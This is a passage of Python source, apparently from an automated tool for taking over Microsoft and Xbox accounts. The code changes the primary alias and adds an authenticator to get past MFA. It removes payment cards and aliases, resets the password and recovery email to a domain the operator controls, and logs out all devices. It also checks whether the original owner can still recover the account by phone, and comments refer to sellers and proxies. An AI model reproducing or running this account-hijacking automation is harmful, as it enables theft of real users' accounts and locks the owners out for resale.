                on_progress=on_progress,
            )
            account_info["microsoft"]["store_content_devices_unlinked"] = (
                (content_result or {}).get("removed") or []
            )
            secure_log.setdefault("removed", {})["store_content_devices"] = (
                (content_result or {}).get("removed") or []
            )
        except Exception as exc:
            log.warning("remove_store_content_devices soft-fail: %s", exc)
            _progress(f"Store content devices: failed ({exc.__class__.__name__})")

        # Add an authenticator before alias change so AddAssocId MFA can be
        # cleared with a TOTP code instead of an email OTP.
        pre_alias_auth_secret = None
        if replace_alias:
            current_auth = str(
                (account_info.get("microsoft") or {}).get("auth_secret") or ""
            )
            if current_auth in ("", "Disabled", "Failed", "Unknown"):
                try:
                    _progress("Adding authenticator for alias verification…")
                    pre_alias_auth_secret = await add_authenticator(
                        session, enable_tfa=False
                    )
                    account_info["microsoft"]["auth_secret"] = pre_alias_auth_secret
                    print(
                        f"[+] - Pre-alias authenticator added "
                        f"({pre_alias_auth_secret})"
                    )
                except Exception as exc:
                    log.warning("pre-alias add_authenticator failed: %s", exc)
            else:
                pre_alias_auth_secret = current_auth

        # Seed login email before alias replace (updated only if MakePrimary wins)
        if main_email:
            account_info["microsoft"]["email"] = main_email

        # Primary alias replace does NOT require security_parameters / t0 —
        # only apicanary + names/manage session (dona-fork flow).
        if replace_alias:
            ms = account_info.get("microsoft") or {}
            # Preserve seller-visible original before promote
            if not ms.get("original_email"):
                ms["original_email"] = ms.get("email") or main_email
                account_info["microsoft"] = ms

            current_primary = str(
                ms.get("email") or main_email or ""
            ).strip().lower()
            requested_local = (
                requested_primary_alias or ""
            ).strip().lower().split("@", 1)[0].strip()
            requested_full = f"{requested_local}@outlook.com" if requested_local else ""
            already_requested = bool(
                requested_local and current_primary == requested_full
            )
            # Already an autosecure sunny* primary — don't burn another replace.
            # If the user explicitly requested a different alias, honor it.
            if already_requested or (
                not requested_local and _is_autosecure_sunny_primary(current_primary)
            ):
                if already_requested:
                    print(
                        f"[+] - Primary already matches requested alias "
                        f"({current_primary}) — skipping alias replace"
                    )
                else:
                    print(
                        f"[+] - Primary already autosecure sunny ({current_primary}) "
                        "— skipping alias replace"
                    )
                account_info["microsoft"]["primary_alias_replaced"] = True
                # Still strip foreign aliases (old outlook / gmail / etc.)
                print("[~] - Removing foreign aliases while keeping primary")
                _progress(f"Primary alias already set: {current_primary}")
            else:
                print("[~] - Changing Primary Alias")
                if requested_local:
                    _progress(f"Changing primary alias to {requested_full}…")
                else:
                    _progress("Changing primary alias to a new sunny@outlook.com address…")
                changed = False
                last_local = ""
                max_alias_attempts = 3
                # If a prior attempt already added a sunny* alias but MakePrimary
                # flaked, promote that one instead of burning a new AddAssocId
                # (MS rate-limits → "try again later").
                pending_sunny_local: str | None = None
                for attempt in range(1, max_alias_attempts + 1):
                    if requested_local:
                        primaryEmail = requested_local
                        print(
                            f"[~] - Primary alias attempt {attempt}/{max_alias_attempts} "
                            f"(requested {primaryEmail}@outlook.com)"
                        )
                    elif pending_sunny_local:
                        primaryEmail = pending_sunny_local
                        print(
                            f"[~] - Primary alias attempt {attempt}/{max_alias_attempts} "
                            f"(re-promote {primaryEmail}@outlook.com)"
                        )
                    else:
                        primaryEmail = f"sunny{uuid.uuid4().hex[:12]}"
                        print(
                            f"[~] - Primary alias attempt {attempt}/{max_alias_attempts} "
                            f"({primaryEmail}@outlook.com)"
                        )
                    last_local = primaryEmail
                    # Refresh canary between retries — stale after MFA / failed AddAssocId
                    try:
                        fresh = await get_cookies(session)
                        if fresh:
                            apicanary = fresh
                    except Exception:
                        pass
                    ms_live = account_info.get("microsoft") or {}
                    proof = _proof_email(ms_live, our_domain=domain)
                    changed = await change_primary_alias(
                        session,
                        primaryEmail,
                        apicanary,
                        security_email=proof,
                        account_email=(
                            ms_live.get("original_email")
                            or ms_live.get("email")
                            or main_email
                        ),
                        password=ms_live.get("password"),
                        totp_secret=(
                            pre_alias_auth_secret
                            or ms_live.get("auth_secret")
                        ),
                    )
                    if changed:
                        account_info["microsoft"]["email"] = f"{primaryEmail}@outlook.com"
                        account_info["microsoft"]["primary_alias_replaced"] = True
                        _progress(f"Primary alias changed: {primaryEmail}@outlook.com")
                        break
                    if getattr(session, "_alias_invalid", None):
                        print(
                            f"[X] - Primary alias invalid: "
                            f"{session._alias_invalid}"
                        )
                        _progress(
                            f"Primary alias invalid — "
                            f"{session._alias_invalid}"
                        )
                        break
                    if getattr(session, "_alias_add_rate_limited", False):
                        print(
                            "[!] - Primary alias blocked: Microsoft alias-add "
                            "limit reached — try again later."
                        )
                        _progress(
                            "Primary alias blocked — Microsoft alias-add "
                            "limit (try again later)"
                        )
                        break
                    if getattr(session, "_mfa_otp_rate_limited", False):
                        print(
                            "[!] - Primary alias blocked: Microsoft rate-limited "
                            "email codes — wait 15–30 minutes before retrying."
                        )
                        _progress(
                            "Primary alias change blocked — Microsoft rate-limited "
                            "email codes (wait 15–30 min)"
                        )
                        break
                    # Detect sunny we already parked on the account
                    if not requested_local:
                        try:
                            from securing.utils.security.change_primary_alias import (
                                _get_manage,
                            )

                            _, _, aliases_now = await _get_manage(session)
                            parked = [
                                a.split("@", 1)[0]
                                for a in aliases_now
                                if a.lower().startswith("sunny")
                                and a.lower().endswith("@outlook.com")
                            ]
                            if parked:
                                pending_sunny_local = parked[0]
                                print(
                                    f"[~] - Sunny alias already on account "
                                    f"({pending_sunny_local}@outlook.com) — "
                                    "will re-promote next attempt"
                                )
                            else:
                                pending_sunny_local = None
                        except Exception:
                            pending_sunny_local = None
                    if attempt < max_alias_attempts:
                        await asyncio.sleep(2.0 * attempt)

                if not changed:
                    # MakePrimary JSON can lie. Confirm via names/manage membername
                    # (old login still exists — live UI uses removeOldPrimary=false)
                    # or GCT if Microsoft dropped the previous Outlook login.
                    try:
                        from securing.utils.security.change_primary_alias import (
                            _confirm_primary_switched,
                        )

                        candidates: list[str] = []
                        if pending_sunny_local:
                            candidates.append(pending_sunny_local)
                        if last_local and last_local not in candidates:
                            candidates.append(last_local)
                        old_login = (
                            ms.get("original_email")
                            or ms.get("email")
                            or main_email
                        )
                        for loc in candidates:
                            full_try = f"{loc}@outlook.com"
                            if await _confirm_primary_switched(
                                session, full_try, old_login
                            ):
                                changed = True
                                account_info["microsoft"]["email"] = full_try
                                account_info["microsoft"][
                                    "primary_alias_replaced"
                                ] = True
                                print(
                                    f"[+] - Primary replace recovered via "
                                    f"post-check ({full_try})"
                                )
                                break
                    except Exception as exc:
                        log.warning(
                            "primary replace post-check failed: %s", exc
                        )

                if not changed:
                    kept = account_info["microsoft"]["email"]
                    account_info["microsoft"]["primary_alias_replaced"] = False
                    _alias_err = (
                        getattr(session, "_alias_invalid", None)
                        or getattr(session, "_alias_last_error", None)
                    )
                    if not _alias_err and getattr(
                        session, "_alias_add_rate_limited", False
                    ):
                        _alias_err = (
                            "Microsoft temporarily limited adding aliases — "
                            "wait a few minutes and retry."
                        )
                    if _alias_err:
                        account_info["microsoft"][
                            "primary_alias_error"
                        ] = str(_alias_err)
                    print(
                        f"[X] - Failed to change Primary Email after "
                        f"{max_alias_attempts} attempts (keeping {kept}; "
                        f"last tried {last_local}@outlook.com)"
                    )
                    _progress(f"Primary alias change failed — kept {kept}")
        else:
            account_info["microsoft"]["primary_alias_replaced"] = None

        current_primary_email = str(
            (account_info.get("microsoft") or {}).get("email") or main_email or ""
        ).strip()

        # Payment cards
        try:
            _progress("Removing payment cards…")
            card_result = await remove_payment_cards(
                session,
                account_info["microsoft"].get("cards") or [],
                on_progress=on_progress,
            )
            account_info["microsoft"]["cards_removed"] = (
                (card_result or {}).get("removed") or []
            )
            secure_log.setdefault("removed", {})["payment_cards"] = (
                (card_result or {}).get("removed") or []
            )
            if (card_result or {}).get("blocked"):
                secure_log.setdefault("blocked", {})["payment_cards"] = (
                    (card_result or {}).get("blocked") or []
                )
            if (card_result or {}).get("previous"):
                prev_info["payment_cards"] = (card_result or {}).get("previous")
        except Exception as exc:
            log.warning("remove_payment_cards soft-fail: %s", exc)
            _progress(f"Payment cards: removal failed ({exc.__class__.__name__})")

        # Billing address book email -> new primary
        try:
            _progress("Updating billing address book email…")
            addr_result = await update_billing_address_emails(
                session,
                current_primary_email,
                on_progress=on_progress,
            )
            account_info["microsoft"]["billing_addresses_updated"] = (
                (addr_result or {}).get("updated") or []
            )
            secure_log.setdefault("updated", {})["billing_addresses"] = (
                (addr_result or {}).get("updated") or []
            )
            if (addr_result or {}).get("previous"):
                prev_info["billing_addresses"] = (addr_result or {}).get("previous")
        except Exception as exc:
            log.warning("update_billing_address_emails soft-fail: %s", exc)
            _progress(f"Billing addresses: update failed ({exc.__class__.__name__})")

        # Xbox contact preferences marketing email -> new primary
        try:
            _progress("Updating Xbox contact preferences email…")
            xbox_result = await update_xbox_contact_preferences(
                session,
                current_primary_email,
                on_progress=on_progress,
                security_email=(
                    account_info.get("microsoft") or {}
                ).get("security_email"),
            )
            account_info["microsoft"]["xbox_contact_email_updated"] = bool(
                (xbox_result or {}).get("updated")
            )
            secure_log.setdefault("updated", {})["xbox_contact_email"] = (
                (xbox_result or {}).get("updated") or False
            )
            if (xbox_result or {}).get("previous"):
                prev_info["xbox_contact"] = (xbox_result or {}).get("previous")
        except Exception as exc:
            log.warning("update_xbox_contact_preferences soft-fail: %s", exc)
            _progress(f"Xbox contact preferences: update failed ({exc.__class__.__name__})")

        # RecoverUser needs a usable recovery code — NOT security_parameters/t0.
        # When i5600 blocks proofs Manage we soft-skip (security_parameters=None)
        # but must still mint a new password + security email via RecoverUser.
        can_recover = bool(
            recovery
            and recovery_code
            and recovery_code not in ("Couldn't Change!", "Failed to generate", "invalid")
        )
        if can_recover:

            security_email = uuid.uuid4().hex[:16]
            from securing.utils.security.password_gen import generate_ms_password
            password = generate_ms_password(14)

            security_email = f"{security_email}@{domain}"
            print(f"[+] - Generated Security Email ({security_email})")
            with DBConnection() as database:
                database.add_security_email(security_email, password)

            # RecoverUser must use the *current* primary. After MakePrimary the
            # sunny@ alias is the login identity — resetting against the old
            # Outlook address often fails parse / leaves sellers with a dead
            # "Login Email" that no longer works.
            recover_login = (
                str(
                    (account_info.get("microsoft") or {}).get("email")
                    or main_email
                    or ""
                ).strip()
                or main_email
            )
            if not security_parameters:
                print(
                    "[!] - RecoverUser without proofs t0 "
                    "(i5600 soft-skip / no security_parameters)"
                )
            print(f"[~] - Automaticly Securing Account... ({recover_login})")
            try:
                data = await recover(
                    session,
                    recover_login,
                    recovery_code,
                    security_email,
                    password,
                )
            except Exception as exc:
                # Keep sunny@ / original_email already written above so give-back
                # embeds never fall back to the deleted Outlook primary.
                logging.exception(
                    "RecoverUser failed after alias steps for %s (login=%s)",
                    main_email,
                    recover_login,
                )
                print(
                    f"[X] - RecoverUser failed ({exc.__class__.__name__}: {exc}) "
                    f"— primary kept as {recover_login}"
                )
                account_info["microsoft"]["recover_error"] = (
                    f"{exc.__class__.__name__}: {exc}"
                )
                raise

            if data and data != "invalid":
                account_info["microsoft"]["security_email"] = security_email
                account_info["microsoft"]["recovery_code"] = data
                account_info["microsoft"]["password"] = password
            else:
                print(f"[X] - Failed to secure this account")
                account_info["microsoft"]["recover_error"] = (
                    "RecoverUser returned no recovery code"
                )
                raise RuntimeError(
                    "RecoverUser returned no recovery code after primary alias change"
                )

        _progress("Removing other account aliases…")
        # Delete other login aliases (non-fatal — manage page often lacks canary)
        # Always keep the current primary so a failed MakePrimary doesn't orphan-delete
        # a freshly added sunny* alias (previous bug).
        # Also runs after sunny-skip so old outlook/gmail aliases still get wiped.
        try:
            from securing.utils.security.force_password import strip_unverified

            ms_now = account_info.get("microsoft") or {}
            alias_result = await delete_aliases(
                session,
                keep_email=ms_now.get("email"),
                security_email=_proof_email(ms_now, our_domain=domain),
                account_email=ms_now.get("original_email") or ms_now.get("email"),
                password=strip_unverified(ms_now.get("password")),
                on_progress=on_progress,
            )
            if isinstance(alias_result, dict):
                secure_log.setdefault("removed", {})["aliases"] = (
                    alias_result.get("removed") or []
                )
                if alias_result.get("failed"):
                    secure_log.setdefault("failed", {})["aliases"] = (
                        alias_result.get("failed") or []
                    )
        except Exception as exc:
            logging.warning("delete_aliases soft-skip: %s", exc)
            print(f"[~] - Skipping alias removal ({exc.__class__.__name__})")

        _progress("Verifying new password…")
        # Always verify password stuck after RecoverUser — MS often rotates the
        # recovery code while silently ignoring the new password. Previously we
        # only ran this when marked UNVERIFIED, so Sell (2FA) got a dead password.
        try:
            from securing.utils.security.force_password import ensure_password_verified

            ms_pwd = str((account_info.get("microsoft") or {}).get("password") or "")
            if ms_pwd and ms_pwd not in ("Unknown", "Couldn't Change!", "Failed"):
                await ensure_password_verified(
                    session,
                    account_info,
                    force_if_unverified=True,
                    force_if_bad=True,
                )
                _pwd_now = str((account_info.get("microsoft") or {}).get("password") or "")
                _progress(
                    "Password: verified"
                    if "UNVERIFIED" not in _pwd_now
                    else "Password: could not be verified"
                )
        except Exception as exc:
            logging.warning("force password soft-skip: %s", exc)
            _progress(f"Password verification failed ({exc.__class__.__name__})")

        # Add Authenticator
        if enable_2fa:
            existing_auth = str(
                (account_info.get("microsoft") or {}).get("auth_secret") or ""
            )
            reuse_auth = bool(
                pre_alias_auth_secret
                and existing_auth
                and existing_auth not in ("", "Disabled", "Failed", "Unknown")
                and not require_2fa
            )
            if reuse_auth:
                _progress("Authenticator already added (2FA requirement off)")
                print(f"[+] - Reusing authenticator ({existing_auth})")
            else:
                _progress(
                    "Adding authenticator + enabling 2FA requirement…"
                    if require_2fa
                    else "Adding authenticator login method (2FA requirement off)…"
                )
            try:
                if reuse_auth:
                    auth = existing_auth
                else:
                    auth = await add_authenticator(session, enable_tfa=require_2fa)
                account_info["microsoft"]["auth_secret"] = auth
                print(f"[+] - Added Authenticator ({auth})")
                if not reuse_auth:
                    _progress(
                        "Authenticator 2FA: added (2FA requirement enabled)"
                        if require_2fa
                        else "Authenticator added (2FA requirement off)"
                    )
            except Exception as exc:
                log.exception("add_authenticator failed")
                print(f"[X] - Failed to add authenticator: {exc.__class__.__name__}: {exc}")
                account_info["microsoft"]["auth_secret"] = "Failed"
                _progress(f"Authenticator 2FA: failed ({exc.__class__.__name__})")
        else:
            print("[~] - enable_2fa is off — skipping authenticator")
            _progress("Authenticator 2FA: not enabled")

        # Logout all devices (non-fatal — proxy ConnectTimeout here used to abort
        # an otherwise fully secured account and return a false failure to sellers).
        if apicanary:
            _progress("Logging out all devices…")
            try:
                logged_out = await logout_all(session, apicanary)
                _progress(
                    "Sessions: logged out all devices"
                    if logged_out
                    else "Sessions: logout-all failed"
                )
            except Exception as exc:
                logging.warning("logout_all soft-skip: %s", exc)
                print(f"[~] - Skipping logout_all ({exc.__class__.__name__})")
                _progress(f"Sessions: logout-all failed ({exc.__class__.__name__})")
        else:
            print("[!] - Skipping logout_all (no apiCanary)")
            _progress("Sessions: logout-all skipped (no apiCanary)")

        _progress("Checking phone/SMS recovery flags…")
        # Phone pullback probe — HasPhone can stay 1 even when smsProofs is empty
        # on the manage page (ghost phone / legacy SMS recovery).
        try:
            from securing.autobuy_hold_check import fetch_credential_type

            probe_email = (
                (account_info.get("microsoft") or {}).get("email")
                or main_email
                or ""
            ).strip()
            has_phone = None
            if probe_email:
                gct = await fetch_credential_type(probe_email)
                creds = (gct or {}).get("Credentials") or {}
                raw = creds.get("HasPhone")
                has_phone = raw in (1, "1", True)
                account_info["microsoft"]["has_phone"] = has_phone
                secure_log.setdefault("summary", {})["has_phone_flag"] = has_phone
                if has_phone:
                    print(
                        "[!] - HasPhone=1 after proof wipe — SMS/ACSR pullback still possible"
                    )
                    _progress("Phone recovery flag: present")
                else:
                    print("[+] - HasPhone cleared (no phone recovery flag)")
                    _progress("Phone recovery flag: clear")
            else:
                account_info["microsoft"]["has_phone"] = None
                _progress("Phone recovery flag: unknown (no email)")
        except Exception as exc:
            logging.warning("HasPhone probe soft-skip: %s", exc)
            account_info["microsoft"]["has_phone"] = None
            _progress(f"Phone recovery flag: check failed ({exc.__class__.__name__})")
        
    try:
        from securing.utils.proxy import get_assigned_proxy, session_proxy_line

        proxy_used = session_proxy_line(session) or get_assigned_proxy(main_email) or ""
        if proxy_used:
            account_info["microsoft"]["proxy_used"] = proxy_used
            secure_log.setdefault("summary", {})["proxy_used"] = proxy_used
    except Exception:
        pass
    try:
        summary_log = {
            "previous": prev_info,
            "removed": secure_log.get("removed") or {},
            "updated": secure_log.get("updated") or {},
            "blocked": secure_log.get("blocked") or {},
            "failed": secure_log.get("failed") or {},
            "summary": secure_log.get("summary") or {},
        }
        logging.info(
            "secure_log %s: %s",
            (account_info.get("microsoft") or {}).get("email") or "",
            json.dumps(summary_log, default=str)[:3000],
        )
        print(f"[+] - Secure change log: {json.dumps(summary_log, default=str)[:1200]}")
    except Exception:
        pass
    _progress("Finalizing secure result…")
    print("[+] - Account has been secured")
    return account_info